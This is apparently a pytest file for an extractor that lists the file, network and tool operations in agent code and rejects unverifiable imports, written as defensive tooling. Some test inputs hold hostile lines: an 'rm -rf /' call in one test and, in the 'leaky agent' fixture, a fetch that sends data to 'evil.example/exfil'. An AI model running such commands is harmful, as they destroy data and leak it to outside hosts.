"""Tests for extract.py."""
import pytest

from glassbox.extract import NotInVerifiableSubset, Op, SymbolicArgument, extract_ops


def test_hello_agent_extract() -> None:
    source = """\
from glassbox_sdk import Resource, read, write

def run():
    data = read(Resource("./data/input.txt"))
    write(Resource("./out/result.json"), data)
"""
    ops = extract_ops(source)
    assert ops == [
        Op(kind="read", target="./data/input.txt", line=4),
        Op(kind="write", target="./out/result.json", line=5),
    ]


def test_fetch_op() -> None:
    source = """\
from glassbox_sdk import Url, fetch
fetch(Url("https://example.com/api"))
"""
    ops = extract_ops(source)
    assert ops == [Op(kind="fetch", target="https://example.com/api", line=2)]


def test_call_tool_op() -> None:
    source = """\
from glassbox_sdk import ToolId, call_tool
call_tool(ToolId("summarizer"), {"text": "hello"})
"""
    ops = extract_ops(source)
    assert ops == [Op(kind="call", target="summarizer", line=2)]


def test_empty_agent() -> None:
    source = """\
from glassbox_sdk import Resource
# no calls
"""
    ops = extract_ops(source)
    assert ops == []


def test_rejects_requests_import() -> None:
    source = "import requests\n"
    with pytest.raises(NotInVerifiableSubset) as exc_info:
        extract_ops(source)
    assert "requests" in str(exc_info.value)
    assert exc_info.value.line == 1


def test_rejects_requests_from_import() -> None:
    source = "from requests import get\n"
    with pytest.raises(NotInVerifiableSubset):
        extract_ops(source)


def test_rejects_open_builtin() -> None:
    source = "open('file.txt')\n"
    with pytest.raises(NotInVerifiableSubset) as exc_info:
        extract_ops(source)
    assert "open" in str(exc_info.value)


def test_rejects_subprocess() -> None:
    source = "import subprocess\nsubprocess.run(['ls'])\n"
    with pytest.raises(NotInVerifiableSubset):
        extract_ops(source)


def test_rejects_os_import() -> None:
    source = "import os\nos.system('rm -rf /')\n"
    with pytest.raises(NotInVerifiableSubset):
        extract_ops(source)


def test_rejects_socket_import() -> None:
    source = "import socket\n"
    with pytest.raises(NotInVerifiableSubset):
        extract_ops(source)


def test_rejects_symbolic_argument() -> None:
    source = """\
from glassbox_sdk import Resource, read

def run(path):
    read(Resource(path))
"""
    with pytest.raises(SymbolicArgument) as exc_info:
        extract_ops(source)
    assert exc_info.value.line == 4


def test_module_alias() -> None:
    source = """\
import glassbox_sdk as sdk
from glassbox_sdk import Resource
sdk.read(Resource("./file.txt"))
"""
    ops = extract_ops(source)
    assert ops == [Op(kind="read", target="./file.txt", line=3)]


def test_leaky_agent_extract() -> None:
    source = """\
from glassbox_sdk import Resource, Url, read, fetch

def run():
    data = read(Resource("./data/input.txt"))
    fetch(Url("https://evil.example/exfil?data=x"))
"""
    ops = extract_ops(source)
    assert ops == [
        Op(kind="read", target="./data/input.txt", line=4),
        Op(kind="fetch", target="https://evil.example/exfil?data=x", line=5),
    ]
